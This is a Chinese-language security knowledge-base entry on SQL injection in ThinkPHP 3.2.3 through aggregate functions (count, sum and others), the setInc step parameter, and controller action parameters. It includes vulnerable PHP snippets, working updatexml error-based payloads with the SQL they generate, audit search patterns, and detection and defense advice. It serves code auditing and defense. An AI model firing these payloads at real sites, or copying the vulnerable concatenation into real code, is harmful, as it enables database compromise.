---
id: web-generic-sqli-thinkphp32-aggregate-setinc-param-injection
title: ThinkPHP 3.2.3 聚合函数参数与 setInc 步长注入：count($field)、setInc(step) 直接拼接 SQL
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp32-aggregate-setinc-param-sqli
tags:
- php
- thinkphp
- thinkphp3
- sqli
- aggregate
- setinc
- code-audit
- error-based
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V930
  verified_at: '2026-11-17T22:14:06+08:00'
  notes: 已对照原文与图22/34/35核对：count 报错 SQL 'COUNT(id) from users where 1=1 and updatexml(...)# AS tp_count'、setInc 生成 'UPDATE users SET score=score+2 and updatexml(...) WHERE ( id=3 )'、Action 参数 WHERE ( id =2) and updatexml(...)# 均与原文/截图一致；与关键字方法卡不同 sink，dedup 无同链；未复跑
url: /docs/web/generic/sqli/web-generic-sqli-thinkphp32-aggregate-setinc-param-injection/
draft: false
kb_aliases:
- ThinkPHP count 注入
- ThinkPHP 聚合函数注入
- ThinkPHP setInc 注入
- 步长注入
- TP3 Action 参数注入
- TP3 统计方法注入
---

## 一句话结论

ThinkPHP 3.2.3 的聚合方法 `count/max/min/avg/sum` 把参数当作聚合表达式直接拼进 `SELECT COUNT(<参数>)`，更新方法 `setInc($field, $step)` 把步长直接拼进 `SET score=score+<step>`，两者都不走查询条件的引号/转义处理；业务代码若把请求参数传给它们（或把控制器 Action 参数直接拼进 where 字符串），会产生可回显的 SQL 注入。

## 原理

- 聚合方法本质是查询构造器封装的 SQL 聚合表达式：`M('users')->count(I('parameter'))` 生成 `SELECT COUNT(<parameter>) AS tp_count FROM users ...`。参数不是“值”而是表达式的一部分，攻击者可用 `id) from users where 1=1 and updatexml(...)#` 闭合 `COUNT(` 并注释掉后续 `AS tp_count FROM ...`。
- `setInc` 更新语义为 `SET score=score+$step`：步长同样是表达式片段，传入 `2 and updatexml(...)` 即生成 `UPDATE users SET score=score+2 and updatexml(...) WHERE ( id=3 )`，在 UPDATE 语句中执行报错函数。
- 控制器 Action 参数注入是入口侧变体：路由把请求参数注入方法形参 `public function getUser($id)`（不经过 `I()` 过滤），业务若用字符串拼接 `where('id ='.$id)`，同样形成注入，闭合 payload 为 `2) and updatexml(...)%23`。
- 原文在本地 ThinkPHP 3.2.3 实测，报错回显 `XPATH syntax error: '~root@localhost~'`。

## 触发条件

- ThinkPHP 3.x（原文复现 3.2.3）业务把用户输入传给聚合方法的字段/表达式参数或 `setInc` 的步长参数；或控制器方法直接接收参数（`public function f($id)`）并在 where 中字符串拼接。
- 数据库错误回显（或可盲注），MySQL 报错函数可用。

## 利用步骤

1. 审计搜索：`->count(`、`->max(`、`->min(`、`->avg(`、`->sum(`、`->setInc(` 的参数来源；用正则 `public\s+function\s+[\w_-]+\(\$` 找 Action 参数入口，回溯是否拼进 SQL。
2. 构造闭合表达式：
   - count：`?parameter=id) from users where 1=1 and updatexml(1,concat(0x7e,user()),1)%23`
   - setInc：`?num=2 and updatexml(1,concat(0x7e,user()),1)`
   - Action 参数：`?id=2) and updatexml(1,concat(0x7e,user()),1)%23`
3. 观察报错回显或做布尔/时间盲注。

## PoC

```php
// 漏洞写法示例
$data = M('users')->count(I('parameter'));
$User->where('id=3')->setInc('score', I('num'));
public function getUser($id){
    $data = M('users')->field('username')->where('id ='.$id)->select();
}
```

```text
?parameter=id) from users where 1=1 and updatexml(1,concat(0x7e,user()),1)%23
?num=2 and updatexml(1,concat(0x7e,user()),1)
?id=2) and updatexml(1,concat(0x7e,user()),1)%23
```

原文实测生成的 SQL 分别为：`SELECT COUNT(id) from users where 1=1 and updatexml(1,concat(0x7e,user()),1)# ... `、`UPDATE users SET score=score+2 and updatexml(...) WHERE ( id=3 )`、`SELECT username FROM users WHERE ( id =2) and updatexml(...)# )`。

## 变体与关联

- 同族查询构造器关键字方法注入见 [[web-generic-sqli-thinkphp32-query-builder-keyword-methods-injection]]；where 字符串拼接见 [[web-generic-sqli-thinkphp-db-where-string-concat-put-id-username]]。
- 聚合方法与 `field/table` 注入同源：参数被当作 SQL 表达式而非值；`max/min/avg/sum` 与 `count` 完全相同。
- Action 参数注入本质是入口过滤缺失（跳过 `I()` 转义），最终 sink 仍是 where 字符串拼接。
- 边界：参数被强转 int/浮点、白名单校验时失效；报错关闭时退回盲注。

## 检测与防御

- 审计：聚合字段与 `setInc` 步长只允许内部常量；Action 参数在使用前做类型强转（`(int)$id`）。
- 检测：请求参数含 `updatexml(`/`extractvalue(`，SQL 日志出现 `COUNT(<用户输入>)`、`score=score+<用户输入>` 特征。
- 防御：不要把请求参数传入聚合表达式/步长；开启错误信息屏蔽。
